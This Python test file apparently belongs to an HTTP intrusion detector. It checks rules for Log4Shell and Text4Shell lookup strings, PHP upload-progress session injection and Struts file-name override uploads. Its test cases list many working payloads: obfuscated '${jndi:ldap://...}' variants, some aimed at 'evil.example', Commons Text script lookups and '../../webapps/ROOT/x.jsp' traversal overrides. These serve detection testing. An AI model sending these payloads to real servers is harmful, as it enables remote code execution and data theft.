    """PHP's measured necessary condition for storing anything.

    Measured symmetrically by reconfiguring the server: a non-file part,
    with a non-empty value, whose name equals the configured
    session.upload_progress.name must PRECEDE the file part. The configured
    name is not on the wire, so the default-name match is reported and the
    configuration-independent half is what gates `stored`.
    """
    f = _php_find([_php_prog(), _php_file(_php_payload_disp())])
    check("HTTP-089 stored=True with the default progress field first",
          f and f.evidence["stored"] is True
          and f.evidence["default_progress_field_precedes"] is True)
    # a custom-named field still arms storage on a server configured for it
    f = _php_find([_php_prog(name=b"MY_CUSTOM_PROGRESS"),
                   _php_file(_php_payload_disp())])
    check("HTTP-089 a custom-named field still arms storage",
          f and f.evidence["stored"] is True
          and f.evidence["default_progress_field_precedes"] is False)
    # nothing precedes it: PHP stores nothing on ANY configuration
    f = _php_find([_php_file(_php_payload_disp())])
    check("HTTP-089 fires with stored=False when nothing precedes",
          f and f.evidence["stored"] is False and f.evidence["armed"] is False)
    # a FILE part named as the progress field does not arm it (measured)
    f = _php_find([_php_file(b'name="' + PHP_PROGRESS + b'"; filename="p.txt"',
                             b"tok"),
                   _php_file(_php_payload_disp())])
    check("HTTP-089 a file part named as the progress field does not arm it",
          f and f.evidence["armed"] is False)
    # an empty value does not arm it (measured)
    f = _php_find([_php_prog(value=b""), _php_file(_php_payload_disp())])
    check("HTTP-089 an empty progress value does not arm it",
          f and f.evidence["armed"] is False)
    # the progress field AFTER the file part does not arm it (measured)
    f = _php_find([_php_file(_php_payload_disp()), _php_prog()])
    check("HTTP-089 a trailing progress field does not arm it",
          f and f.evidence["armed"] is False)
    # a non-file part's name is never stored (measured)
    f = _php_find([_php_prog(),
                   (b'Content-Disposition: form-data; name="h|'
                    + PHP_OBJ_ESC + b'"', b"v")])
    check("HTTP-089 a non-file part's name is stored=False",
          f and f.evidence["stored"] is False
          and f.evidence["file_part"] is False)


def test_http_089_evidence():
    raw = _php_multipart([_php_prog(), _php_file(_php_payload_disp(),
                                                 b"SECRETBODY")],
                         cookie=b"PHPSESSID=SESSIONMARKER")
    f = [x for x in _ex(raw) if x.code == "HTTP-089"][0]
    e = f.evidence
    check("HTTP-089 names the parameter", e["param"] == "filename")
    check("HTTP-089 reports the part index", e["part_index"] == 1)
    check("HTTP-089 reports the class name", e["class_name"] == "stdClass")
    check("HTTP-089 reports the record shape", e["record_shape"] is True)
    check("HTTP-089 reports the declared length", e["declared_length"] == 8)
    check("HTTP-089 digests the value",
          e["value_digest"].startswith("sha256:"))
    blob = repr(e)
    check("HTTP-089 never logs the part body", "SECRETBODY" not in blob)
    check("HTTP-089 never logs the session cookie value",
          "SESSIONMARKER" not in blob)
    check("HTTP-089 reports the session cookie as a boolean only",
          e["session_cookie_present"] is True)
    check("HTTP-089 does not log the value by default", "payload" not in e)
    check("HTTP-089 says delivery, never a torn write",
          "not on the wire and is not inferred" in e["note"])
    cfg = hw.WatchConfig(log_attack_payload=True)
    f2 = [x for x in _ex(raw, cfg) if x.code == "HTTP-089"][0]
    check("HTTP-089 logs the parameter only when asked",
          "stdClass" in f2.evidence.get("payload", ""))
    check("HTTP-089 still withholds the body and cookie when asked",
          "SECRETBODY" not in repr(f2.evidence)
          and "SESSIONMARKER" not in repr(f2.evidence))


def test_http_089_r2_counter_only():
    """R2's scalar shape is a counter, never a finding."""
    w = hw.HttpWatch()
    for tok in (b"auth|b:1;", b"uid|i:0;", b"n|N;", b"a|a:0:{}",
                b"s|s:3:abc"):
        out = w.feed("x", "10.0.0.5", "10.0.0.9", 80,
                     _php_multipart([_php_prog(),
                                     _php_file(b'name="f1"; filename="'
                                               + tok + b'"')]),
                     True, now=1.0)
        check(f"R2 never alerts on the scalar shape {tok!r}",
              not any(f.code == "HTTP-089" for f in out))
    check("R2 counts the scalar record shapes",
          w.stats["php_scalar_record_shape"] >= 4)
    check("php_scalar_record ignores a value with no pipe",
          hw.php_scalar_record(b"s:3:abc") is None)
    check("php_scalar_record ignores an unrecognised tail",
          hw.php_scalar_record(b"name|notatoken") is None)


# ---------------------------------------------------------------------------
# HTTP-091 / HTTP-092: the lookup-grammar walker. The verdicts here are the
# ones the real Log4j and Commons Text engines produce; the xcheck tier runs
# them and requires exact agreement over a generated corpus.
# ---------------------------------------------------------------------------
JNDI = b"${jndi:ldap://h/a}"
SCRIPT = b"${script:javascript:1}"


def _lk(name, value, target=b"/"):
    return (b"GET " + target + b" HTTP/1.1\r\nHost: v\r\n" + name + b": "
            + value + b"\r\n\r\n")


def test_lookup_walker_log4j_reaches():
    """Every obfuscation measured to reach jndi on the real engine."""
    T = b":ldap://h/a}"
    for label, v in [
        ("the plain form", b"${jndi" + T),
        ("lower nested in the name", b"${${lower:j}ndi" + T),
        ("upper nested in the name", b"${${upper:j}ndi" + T),
        ("a default per character",
         b"${${::-j}${::-n}${::-d}${::-i}" + T),
        ("an unset env default", b"${${env:NOPE_X:-j}ndi" + T),
        ("an unset sys default", b"${${sys:NOPE_X:-j}ndi" + T),
        ("a quoted date literal", b"${${date:'j'}ndi" + T),
        ("a quoted date literal, uppercase", b"${${date:'J'}ndi" + T),
        ("an all-caps prefix", b"${JNDI" + T),
        ("a mixed-case prefix", b"${jNdI" + T),
        ("a lookup inside a default", b"${::-${jndi" + T + b"}"),
        ("a nested lookup in the argument", b"${jndi:${lower:L}DAP://h/a}"),
        ("double nesting", b"${${lower:${upper:j}}ndi" + T),
        ("a default holding a nested lookup",
         b"${${env:NOPE_X:-${lower:J}}ndi" + T),
        ("literal text plus nesting", b"${j${::-n}di" + T),
        ("the whole name lowered", b"${${lower:JNDI}" + T),
        ("the dns scheme", b"${jndi:dns://h/a}"),
        ("embedded mid-string", b"Mozilla/5.0 ${jndi" + T + b" trailing"),
        ("a default after the uri", b"${jndi:ldap://h/a:-x}"),
    ]:
        w = hw.walk_lookups(v, hw.LOG4J_PROFILE)
        check(f"walker log4j reaches jndi: {label}",
              [h["lookup"] for h in w.hits] == ["jndi"])


def test_lookup_walker_log4j_does_not():
    """Every form measured NOT to reach jndi on the real engine."""
    T = b":ldap://h/a}"
    for label, v in [
        ("an escaped dollar", b"$${jndi" + T),
        ("a leading space", b"${ jndi" + T),
        ("a space before the colon", b"${jndi " + T),
        ("Turkish dotted I", "${jnd\u0130:ldap://h/a}".encode()),
        ("a dotless i", "${jnd\u0131:ldap://h/a}".encode()),
        ("fullwidth letters", "${\uff4a\uff4e\uff44\uff49:ldap://h/a}".encode()),
        ("no re-scan of concatenated output", b"${::-$}{jndi" + T),
        ("percent-encoding", b"%24%7Bjndi:ldap://h/a%7D"),
        ("an unrendered template", b"${requestId}"),
        ("a bash-style default", b"${jndi:-fallback}"),
        ("a tab inside the prefix", b"${jn\tdi" + T),
        ("a newline after the opener", b"${\njndi" + T),
        ("the escaped self-referential shape",
         b"${${::-${::-$${::-j}}}ndi" + T),
    ]:
        w = hw.walk_lookups(v, hw.LOG4J_PROFILE)
        check(f"walker log4j stays silent: {label}", not w.hits)


def test_lookup_walker_commons_text():
    """Commons Text, where substitution in variable names is OFF."""
    import base64 as _b64
    b = _b64.b64encode(b"${script:js:1}")
    b2 = _b64.b64encode(b"${urlDecoder:%24%7Bscript%3Ajs%3A1%7D}")
    for label, v, want in [
        ("the plain script lookup", b"${script:javascript:1}", ["script"]),
        ("an all-caps prefix", b"${SCRIPT:js:1}", ["script"]),
        ("a mixed-case prefix", b"${ScRiPt:js:1}", ["script"]),
        ("a base64Decoder wrap", b"${base64Decoder:" + b + b"}", ["script"]),
        ("a urlDecoder wrap",
         b"${urlDecoder:%24%7Bscript%3Ajs%3A1%7D}", ["script"]),
        ("two decoder layers", b"${base64Decoder:" + b2 + b"}", ["script"]),
        ("the url lookup", b"${url:UTF-8:http://h/x}", ["url"]),
        ("the dns lookup", b"${dns:address|h}", ["dns"]),
        ("embedded mid-string", b"abc ${script:js:1} def", ["script"]),
        # nested NAMES are off, so these do not reach a lookup
        ("a nested name", b"${${::-s}cript:js:1}", []),
        ("an escaped dollar", b"$${script:js:1}", []),
        ("a leading space", b"${ script:js:1}", []),
        ("an env default holding the lookup",
         b"${env:NOPE_X:-${script:js:1}}", []),
        ("double URL-encoding",
         b"${urlDecoder:%2524%257Bscript%253Ajs%253A1%257D}", []),
        ("a bash-style url default", b"${url:-http://h/x}", []),
    ]:
        w = hw.walk_lookups(v, hw.CTEXT_PROFILE)
        check(f"walker commons-text: {label}",
              [h["lookup"] for h in w.hits] == want)
    # the ':-' scan stops at the first '${' when nested names are off, so
    # the argument keeps the brace rather than splitting a default off it
    w = hw.walk_lookups(b"${dns:${::-a}ddress|h}", hw.CTEXT_PROFILE)
    check("walker commons-text: the ':-' scan stops at the first '${'",
          w.hits and w.hits[0]["target"] == "${::-a")


def test_lookup_walker_profiles_are_separate():
    check("the log4j profile does not resolve script",
          not hw.walk_lookups(SCRIPT, hw.LOG4J_PROFILE).hits)
    check("the commons-text profile does not resolve jndi",
          not hw.walk_lookups(JNDI, hw.CTEXT_PROFILE).hits)
    check("neither profile walks a carrier with no '${'",
          not hw.walk_lookups(b"Mozilla/5.0 jndi ldap://h/a",
                              hw.LOG4J_PROFILE).hits)
    check("the cheap gate costs no expansions",
          hw.walk_lookups(b"Mozilla/5.0", hw.LOG4J_PROFILE).expansions == 0)


def test_lookup_walker_opaque_cannot_complete():
    """An OPAQUE value must never be able to COMPLETE a dangerous prefix.

    Neither library has a substring function, so unknown text cannot be cut
    down into "jndi" or "script" either.
    """
    for v in (b"${${env:PATH}ndi:ldap://h/a}",
              b"${${sys:user.name}ndi:ldap://h/a}",
              b"${${date:yyyy}ndi:ldap://h/a}",
              b"${${java:version}ndi:ldap://h/a}",
              b"${j${env:X}ndi:ldap://h/a}"):
        check(f"an opaque value cannot complete a prefix: {v!r}",
              not hw.walk_lookups(v, hw.LOG4J_PROFILE).hits)
    # but an opaque ARGUMENT must not suppress the hit: the prefix is what
    # makes it dangerous, not the target
    w = hw.walk_lookups(b"${jndi:${env:EVIL_HOST}}", hw.LOG4J_PROFILE)
    check("an opaque argument still reports the hit",
          w.hits and w.hits[0]["target_opaque"] is True)
    check("an unquoted date pattern is opaque",
          not hw.walk_lookups(b"${${date:yyyyMMdd}ndi:ldap://h/a}",
                              hw.LOG4J_PROFILE).hits)
    check("an unterminated date quote is opaque",
          not hw.walk_lookups(b"${${date:'j}ndi:ldap://h/a}",
                              hw.LOG4J_PROFILE).hits)


def test_lookup_walker_budget():
    """A cap must emit a signal, never pass silently."""
    deep = b"${" * 400 + b"jndi:ldap://h/a" + b"}" * 400
    w = hw.walk_lookups(deep, hw.LOG4J_PROFILE)
    check("the walker terminates on deeply nested input", True)
    check("the walker signals the budget rather than passing silently",
          w.budget_exceeded is True)
    wide = b"".join(b"${env:X%d:-a}" % i for i in range(2000))
    w2 = hw.walk_lookups(wide, hw.LOG4J_PROFILE)
    check("the expansion cap signals too", w2.budget_exceeded is True)
    # The counter records ATTEMPTED expansions, which keeps rising with the
    # carrier length; what the cap bounds is the WORK, because every
    # attempt past it resolves to OPAQUE instead of recursing. So the
    # invariant is no amplification: never more attempts than the carrier
    # could contain openers for.
    check("the expansion counter never amplifies beyond the carrier",
          w2.expansions <= wide.count(hw.LOOKUP_OPEN))
    check("no work happens past the cap",
          not hw.walk_lookups(wide, hw.LOG4J_PROFILE).hits)
    # the budget reaches the operator as a counter
    w3 = hw.HttpWatch()
    w3.feed("x", "10.0.0.5", "10.0.0.9", 80, _lk(b"User-Agent", deep),
            True, now=1.0)
    check("the budget signal is counted",
          w3.stats["walker_budget_exceeded"] >= 1)


def test_lookup_carriers():
    """Fixed-decoding carriers only, and bodies never."""
    def labels(raw):
        msgs = hw.parse_messages(raw) if hasattr(hw, "parse_messages") else None
        return None
    for label, raw in [
        ("User-Agent", _lk(b"User-Agent", JNDI)),
        ("X-Api-Version", _lk(b"X-Api-Version", JNDI)),
        ("Referer", _lk(b"Referer", JNDI)),
        ("X-Forwarded-For", _lk(b"X-Forwarded-For", JNDI)),
        ("a cookie value", _lk(b"Cookie", b"sid=a; tok=" + JNDI)),
        ("a percent-encoded cookie value",
         _lk(b"Cookie", b"tok=%24%7Bjndi%3Aldap%3A%2F%2Fh%2Fa%7D")),
        ("the raw target", _lk(b"X-N", b"x", b"/a" + JNDI)),
        ("a query parameter value", _lk(b"X-N", b"x", b"/s?q=" + JNDI)),
        ("a percent-encoded query value",
         _lk(b"X-N", b"x", b"/s?q=%24%7Bjndi%3Aldap%3A%2F%2Fh%2Fa%7D")),
        ("a query parameter name", _lk(b"X-N", b"x", b"/s?" + JNDI + b"=1")),
    ]:
        check(f"HTTP-091 fires in the carrier {label}",
              "HTTP-091" in {f.code for f in _ex(raw)})
    # bodies are out of scope, on every content type
    for ct, body in [
        (b"application/x-www-form-urlencoded", b"log=" + JNDI),
        (b"application/json", b'{"ua":"' + JNDI + b'"}'),
        (b"text/plain", b"a log line mentioning " + JNDI),
    ]:
        raw = (b"POST /x HTTP/1.1\r\nHost: v\r\nContent-Type: " + ct
               + b"\r\nContent-Length: " + str(len(body)).encode()
               + b"\r\n\r\n" + body)
        check(f"HTTP-091 never scans a {ct.decode()} body",
              "HTTP-091" not in {f.code for f in _ex(raw)})


def test_lookup_basic_credentials():
    """Scanned, never logged - not even behind the payload knob."""
    import base64 as _b64
    creds = _b64.b64encode(b"${jndi:ldap://h/a}:pw")
    raw = _lk(b"Authorization", b"Basic " + creds)
    f = [x for x in _ex(raw) if x.code == "HTTP-091"][0]
    check("HTTP-091 scans Basic credentials",
          f.evidence["carrier"] == "basic_credentials")
    check("HTTP-091 never logs the credential bytes",
          creds.decode() not in repr(f.evidence)
          and "payload" not in f.evidence)
    cfg = hw.WatchConfig(log_attack_payload=True)
    f2 = [x for x in _ex(raw, cfg) if x.code == "HTTP-091"][0]
    check("HTTP-091 withholds credentials even with the payload knob on",
          "payload" not in f2.evidence)
    # an ordinary Basic header is not a carrier at all
    ok = _b64.b64encode(b"alice:secret")
    check("HTTP-091 silent on ordinary Basic credentials",
          "HTTP-091" not in {f.code
                             for f in _ex(_lk(b"Authorization", b"Basic " + ok))})


def test_lookup_evidence():
    raw = _lk(b"User-Agent", b"${${lower:j}ndi:dns://evil.example:1389/a}")
    f = [x for x in _ex(raw) if x.code == "HTTP-091"][0]
    e = f.evidence
    check("HTTP-091 labels the carrier", e["carrier"] == "header:user-agent")
    check("HTTP-091 marks it obfuscated", e["obfuscated"] is True)
    check("HTTP-091 reports the scheme as an IOC", e["scheme"] == "dns")
    check("HTTP-091 reports the endpoint as an IOC",
          e["endpoint"] == "evil.example:1389")
    check("HTTP-091 downgrades the dns scheme to high",
          e["severity_class"] == "high")
    check("HTTP-091 records which grammar features were used",
          "nested_name" in e["features"])
    check("HTTP-091 names the other lookups seen", "lower" in e["lookups_seen"])
    check("HTTP-091 digests the carrier",
          e["carrier_digest"].startswith("sha256:"))
    check("HTTP-091 says delivery attempt, not compromise",
          "delivery attempt" in e["note"])
    check("HTTP-091 warns that scanning noise is expected",
          "background noise" in e["note"])
    f = [x for x in _ex(_lk(b"User-Agent", JNDI)) if x.code == "HTTP-091"][0]
    check("HTTP-091 marks a literal as not obfuscated",
          f.evidence["obfuscated"] is False)
    check("HTTP-091 ldap scheme stays critical",
          f.evidence["severity_class"] == "critical")
    # exfiltration lookups are named, never resolved
    f = [x for x in _ex(_lk(b"User-Agent",
                            b"${jndi:ldap://h/${sys:java.version}}"))
         if x.code == "HTTP-091"][0]
    check("HTTP-091 names a nested exfiltration lookup",
          "sys" in f.evidence["lookups_seen"]
          and f.evidence["nested_in_argument"] is True)
    # commons-text evidence
    import base64 as _b64
    b = _b64.b64encode(b"${script:js:1}")
    f = [x for x in _ex(_lk(b"User-Agent", b"${base64Decoder:" + b + b"}"))
         if x.code == "HTTP-092"][0]
    check("HTTP-092 records the decoder chain",
          f.evidence["decoder_layers"] == "base64Decoder")
    check("HTTP-092 names the script engine only",
          f.evidence["script_engine"] == "js")
    check("HTTP-092 classes script as critical",
          f.evidence["severity_class"] == "critical")
    f = [x for x in _ex(_lk(b"User-Agent", b"${url:UTF-8:http://evil/x}"))
         if x.code == "HTTP-092"][0]
    check("HTTP-092 classes url as high", f.evidence["severity_class"] == "high")
    f = [x for x in _ex(_lk(b"User-Agent", b"${dns:address|evil.example}"))
         if x.code == "HTTP-092"][0]
    check("HTTP-092 classes dns as medium",
          f.evidence["severity_class"] == "medium")
    check("HTTP-092 records the dns query name",
          f.evidence["dns_query"] == "address|evil.example")


def test_lookup_real_client_corpus():
    """Real client headers must never fire."""
    corpus = [
        b"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        b"(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
        b"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15"
        b" (KHTML, like Gecko) Version/18.0 Safari/605.1.15",
        b"curl/8.5.0", b"python-requests/2.32.3", b"Go-http-client/2.0",
        b"okhttp/4.12.0", b"PostmanRuntime/7.39.0",
        b"Apache-HttpClient/4.5.14 (Java/17.0.9)",
        b"Java/21.0.1", b"axios/1.7.2", b"node-fetch/3.3.2",
        b"Datadog Agent/7.52.0", b"Prometheus/2.51.0",
        b"GoogleHC/1.0", b"ELB-HealthChecker/2.0",
        b"kube-probe/1.29", b"Amazon CloudFront",
        # shapes that merely look templated
        b"client/${VERSION}", b"build ${CI_COMMIT_SHA}",
        b"${project.version}", b"Mozilla/5.0 $$ {jndi}",
        b"a${b}c", b"${}", b"${:}", b"${:-}", b"$${}",
    ]
    for ua in corpus:
        got = {f.code for f in _ex(_lk(b"User-Agent", ua))}
        check(f"no lookup finding on the real client header {ua[:44]!r} "
              f"(got {sorted(got)})",
              not ({"HTTP-091", "HTTP-092"} & got))


def test_lookup_registry():
    for code, cves in [("HTTP-091", {"CVE-2021-44228", "CVE-2021-45046"}),
                       ("HTTP-092", {"CVE-2022-42889"})]:
        d = hw.FINDING_REGISTRY[code]
        check(f"{code} is tier E", d.tier == "E")
        check(f"{code} carries its CVEs", set(d.cves) == cves)
    check("HTTP-089 is tier F", hw.FINDING_REGISTRY["HTTP-089"].tier == "F")
    for cve in ("CVE-2021-45105", "CVE-2021-44832"):
        check(f"{cve} is recorded as deferred", cve in hw.DEFERRED_CVES)
    check("the recursion DoS is deferred for being below the bar",
          "below" in hw.DEFERRED_CVES["CVE-2021-45105"])
    check("Text4Shell is recorded as not in KEV",
          hw.CVE_CATALOG["CVE-2022-42889"]["kev"] is False)
    check("Log4Shell is recorded as KEV with its date",
          hw.CVE_CATALOG["CVE-2021-44228"]["kev_added"] == "2021-12-10")



# ---------------------------------------------------------------------------
# HTTP-093 / 094 / 095: the Struts parameter-name rules. Every decoding
# claim here is a measurement - Commons FileUpload 1.5 for the multipart
# side, the JDK's URLDecoder and Character methods for the rest.
# ---------------------------------------------------------------------------
def _st_mp(parts, boundary=b"----pb", method=b"POST",
           target=b"/upload.action"):
    body = b""
    for h, v in parts:
        body += b"--" + boundary + b"\r\n" + h + b"\r\n\r\n" + v + b"\r\n"
    body += b"--" + boundary + b"--\r\n"
    return (method + b" " + target + b" HTTP/1.1\r\nHost: v\r\n"
            b"Content-Type: multipart/form-data; boundary=" + boundary
            + b"\r\nContent-Length: " + str(len(body)).encode()
            + b"\r\n\r\n" + body)


def _st_file(name, fn=b"a.txt", val=b"DATA"):
    return (b'Content-Disposition: form-data; name="' + name
            + b'"; filename="' + fn + b'"\r\nContent-Type: text/plain', val)


def _st_field(name, val=b"x"):
    return (b'Content-Disposition: form-data; name="' + name + b'"', val)


def _st_query(q, target=b"/x.action"):
    return b"GET " + target + b"?" + q + b" HTTP/1.1\r\nHost: v\r\n\r\n"


def _st_urlenc(body, target=b"/x.action"):
    return (b"POST " + target + b" HTTP/1.1\r\nHost: v\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)


def _st_codes(raw):
    return {f.code for f in _ex(raw)}


def _st_find(raw, code):
    for f in _ex(raw):
        if f.code == code:
            return f
    return None


def test_servlet_decode():
    """Servlet parameter decoding, measured against the JDK's URLDecoder in
    both UTF-8 and ISO-8859-1."""
    D = hw.servlet_decode
    check("servlet decode: a percent escape resolves",
          D(b"redirect:%24%7Bx%7D") == b"redirect:${x}")
    check("servlet decode: '+' is a space",
          D(b"a+b") == b"a b")
    check("servlet decode: %20 is a space", D(b"a%20b") == b"a b")
    check("servlet decode: lowercase hex works", D(b"%7b") == b"{")
    check("servlet decode: a plain name is unchanged",
          D(b"action:save") == b"action:save")
    # the double-encoding case the preflight calls out: Struts sees %24{,
    # not ${, so this must not become an attack
    check("servlet decode: double-encoding yields %24{ and not ${",
          D(b"redirect:%2524%7Bx%7D") == b"redirect:%24{x}")
    check("servlet decode: double-encoded %23 yields %23 and not #",
          D(b"method:%2523x") == b"method:%23x")
    # a malformed escape makes URLDecoder THROW, so the container never
    # hands Struts a parameter at all. None means "no such parameter".
    for bad in (b"%ZZ", b"100%", b"%", b"%A", b"a%GG b", b"x%2"):
        check(f"servlet decode: a malformed escape {bad!r} yields no "
              f"parameter", D(bad) is None)
    # neither charset can manufacture an ASCII token, which is why the
    # charset choice provably cannot change a verdict here
    check("servlet decode: a non-ASCII byte cannot manufacture an opener",
          hw.STRUTS_OGNL_OPENERS[0] not in (D(b"%E2%82%AC") or b""))


def test_fileupload_disposition_params():
    """Content-Disposition as Commons FileUpload 1.5 reads it.

    Three measured divergences from php_disposition_params, each of which
    would be wrong in a different direction if the PHP profile were reused.
    """
    F = hw.fileupload_disposition_params
    check("fileupload: the quoted form parses",
          F(b'form-data; name="Upload"; filename="a.txt"')[b"name"]
          == b"Upload")
    check("fileupload: an unquoted value parses",
          F(b"form-data; name=Upload; filename=a.txt")[b"name"] == b"Upload")
    # divergence 1: a single quote does NOT quote, unlike PHP
    check("fileupload: a single quote is NOT a quoting character",
          F(b"form-data; name='Upload'; filename='a.txt'")[b"name"]
          == b"'Upload'")
    # divergence 2: OWS before '=' IS accepted, unlike PHP
    check("fileupload: OWS before '=' is accepted",
          F(b'form-data; name ="Upload"; filename ="a.txt"')[b"name"]
          == b"Upload")
    check("fileupload: OWS after '=' is accepted",
          F(b'form-data; name= "Upload"')[b"name"] == b"Upload")
    # divergence 3: name*= with no plain name drops the part entirely
    check("fileupload: name*= alone drops the part",
          F(b"form-data; name*=UTF-8''Upload; filename=\"a.txt\"") is None)
    check("fileupload: name*= beside a plain name is ignored",
          F(b'form-data; name="dummy"; name*=UTF-8\'\'Upload;'
            b' filename="a.txt"')[b"name"] == b"dummy")
    # agreements with the PHP profile
    # Measured: the jar does NOT unescape. A backslash stops the next
    # character from closing the quoted string and then stays in the value,
    # which is the fourth place this decoder differs from PHP's.
    check("fileupload: a backslash keeps a quote from closing the string, "
          "and stays in the value",
          F(b'form-data; name="Up\\"load"')[b"name"] == b'Up\\"load')
    check("fileupload: a lone backslash stays literal",
          F(b'form-data; name="Up\\load"')[b"name"] == b"Up\\load")
    check("fileupload: a trailing backslash is kept and the unterminated "
          "quote tolerated",
          F(b'form-data; name="Upload\\"')[b"name"] == b"Upload\\")
    check("fileupload: this is NOT how the PHP profile reads it",
          hw.php_disposition_params(b'form-data; name="Up\\"load"')[0][b"name"]
          == b'Up"load')
    check("fileupload: the last duplicate name wins",
          F(b'form-data; name="first"; name="second"')[b"name"] == b"second")
    check("fileupload: the last duplicate filename wins",
          F(b'form-data; name="U"; filename="one"; filename="two"')[b"filename"]
          == b"two")
    check("fileupload: parameter names fold case",
          F(b'form-data; NAME="Upload"; FILENAME="a.txt"')[b"name"]
          == b"Upload")
    check("fileupload: filename* is ignored",
          F(b'form-data; name="U"; filename="d.txt";'
            b" filename*=UTF-8''%E2%82%AC.txt")[b"filename"] == b"d.txt")
    check("fileupload: a quoted semicolon stays in the value",
          F(b'form-data; name="a;b"')[b"name"] == b"a;b")
    check("fileupload: a dotted name is preserved",
          F(b'form-data; name="user.avatar"')[b"name"] == b"user.avatar")
    # an empty filename is still a filename parameter, so still a file part
    check("fileupload: an empty filename is still present",
          F(b'form-data; name="U"; filename=""') .get(b"filename") == b"")


def test_fileupload_part_split():
    """Which parts are files and which are fields, as the jar decides."""
    parts, _ = hw.parse_multipart(
        _st_mp([_st_file(b"Upload"), _st_field(b"desc")]).split(b"\r\n\r\n", 1)[1],
        b"----pb")
    files, fields = hw.fileupload_part_names(parts)
    check("part split: the file part is a file", files == [b"Upload"])
    check("part split: the plain part is a field",
          [n for _, n in fields] == [b"desc"])
    # measured: filename="" still yields isFormField()==false
    parts, _ = hw.parse_multipart(
        _st_mp([_st_file(b"Upload", b"")]).split(b"\r\n\r\n", 1)[1], b"----pb")
    files, fields = hw.fileupload_part_names(parts)
    check("part split: an empty filename is still a file part",
          files == [b"Upload"] and not fields)
    # a part the jar drops contributes neither
    parts, _ = hw.parse_multipart(
        _st_mp([(b"Content-Disposition: form-data; name*=UTF-8''Upload; "
                 b'filename="a.txt"\r\nContent-Type: text/plain', b"D")]
               ).split(b"\r\n\r\n", 1)[1], b"----pb")
    files, fields = hw.fileupload_part_names(parts)
    check("part split: a dropped part contributes nothing",
          not files and not fields)


def test_struts_param_leaf():
    """The OGNL leaf: a trailing [n] stripped, then the segment after the
    last dot. This is what makes the two attacker variations equivalent."""
    L = hw.struts_param_leaf
    for src, want in [
        (b"uploadFileName", b"uploadFileName"),
        (b"top.UploadFileName", b"UploadFileName"),
        (b"[0].UploadFileName", b"UploadFileName"),
        (b"a.b.c.UploadFileName", b"UploadFileName"),
        (b"x.avatarFileName", b"avatarFileName"),
        (b"UploadFileName[0]", b"UploadFileName"),
        (b"top.UploadFileName[12]", b"UploadFileName"),
        (b"docFileNameHint", b"docFileNameHint"),
        (b"", b""),
        (b".", b""),
    ]:
        check(f"struts leaf: {src!r} -> {want!r}", L(src) == want)


def test_http_093_positives():
    for label, parts in [
        ("the S2-067 PoC",
         [_st_file(b"Upload"), _st_field(b"top.UploadFileName", b"../../x.jsp")]),
        ("the S2-066 case variant",
         [_st_file(b"Upload"), _st_field(b"uploadFileName", b"../../x.jsp")]),
        ("a ContentType override",
         [_st_file(b"Upload"), _st_field(b"UploadContentType", b"text/x")]),
        ("an all-caps property",
         [_st_file(b"Upload"), _st_field(b"UPLOADFILENAME", b"x.jsp")]),
        ("a [0]. prefix",
         [_st_file(b"Upload"), _st_field(b"[0].UploadFileName", b"x.jsp")]),
        ("a deep OGNL prefix",
         [_st_file(b"Upload"), _st_field(b"a.b.UploadFileName", b"x.jsp")]),
        ("a dotted file field",
         [_st_file(b"user.avatar"), _st_field(b"x.avatarFileName", b"x.jsp")]),
        ("an empty filename on the file part",
         [_st_file(b"Upload", b""), _st_field(b"UploadFileName", b"x.jsp")]),
        ("the override before the file part",
         [_st_field(b"UploadFileName", b"x.jsp"), _st_file(b"Upload")]),
        ("a second file part being the target",
         [_st_file(b"ok"), _st_file(b"Upload"),
          _st_field(b"UploadFileName", b"x.jsp")]),
    ]:
        check(f"HTTP-093 fires on {label}",
              "HTTP-093" in _st_codes(_st_mp(parts)))
    # the query-string carrier
    check("HTTP-093 fires on an override in the query string",
          "HTTP-093" in _st_codes(_st_mp(
              [_st_file(b"Upload")],
              target=b"/upload.action?top.UploadFileName=../../x.jsp")))
    check("HTTP-093 fires on a percent-encoded query override",
          "HTTP-093" in _st_codes(_st_mp(
              [_st_file(b"Upload")],
              target=b"/upload.action?top.UploadFileName=%2E%2E%2Fx.jsp")))


def test_http_093_negatives():
    for label, parts in [
        ("a normal upload with text fields",
         [_st_file(b"Upload"), _st_field(b"description", b"hello"),
          _st_field(b"token", b"abc")]),
        ("a lookalike field name",
         [_st_file(b"doc"), _st_field(b"docFileNameHint", b"x")]),
        ("a field that only shares a suffix",
         [_st_file(b"Upload"), _st_field(b"OtherFileName", b"x")]),
        ("a field naming a property of no file part",
         [_st_file(b"Upload"), _st_field(b"avatarFileName", b"x")]),
        ("the file part's own name repeated",
         [_st_file(b"Upload"), _st_field(b"Upload", b"x")]),
        ("a field whose leaf merely contains the property",
         [_st_file(b"Upload"), _st_field(b"xUploadFileName", b"x")]),
        ("a part the jar drops",
         [(b"Content-Disposition: form-data; name*=UTF-8''Upload; "
           b'filename="a.txt"\r\nContent-Type: text/plain', b"D"),
          _st_field(b"UploadFileName", b"x.jsp")]),
        ("no file part at all",
         [_st_field(b"desc", b"x"), _st_field(b"UploadFileName", b"x.jsp")]),
    ]:
        check(f"HTTP-093 silent on {label}",
              "HTTP-093" not in _st_codes(_st_mp(parts)))
    # a urlencoded request with the name but no file part
    check("HTTP-093 silent on urlencoded uploadFileName with no file part",
          "HTTP-093" not in _st_codes(_st_urlenc(b"uploadFileName=../../x.jsp")))
    # file CONTENT is never inspected
    check("HTTP-093 never inspects file content",
          "HTTP-093" not in _st_codes(_st_mp(
              [_st_file(b"Upload", b"a.txt", b"UploadFileName=../../x.jsp")])))


def test_http_093_evidence():
    f = _st_find(_st_mp([_st_file(b"Upload"),
                         _st_field(b"top.UploadFileName",
                                   b"../../webapps/ROOT/x.jsp")]), "HTTP-093")
    e = f.evidence
    check("HTTP-093 names the file field", e["file_field"] == "Upload")
    check("HTTP-093 names the overridden property",
          e["overridden_property"] == "uploadfilename")
    check("HTTP-093 reports the property kind",
          e["property_kind"] == "FileName")
    check("HTTP-093 marks the OGNL prefix", e["prefixed"] is True)
    check("HTTP-093 lists the file fields", e["file_fields"] == ["Upload"])
    check("HTTP-093 flags traversal", e["traversal"] is True)
    check("HTTP-093 flags a jsp target", e["jsp_target"] is True)
    check("HTTP-093 escalates to critical", e["severity_class"] == "critical")
    check("HTTP-093 digests the value",
          e["value_digest"].startswith("sha256:"))
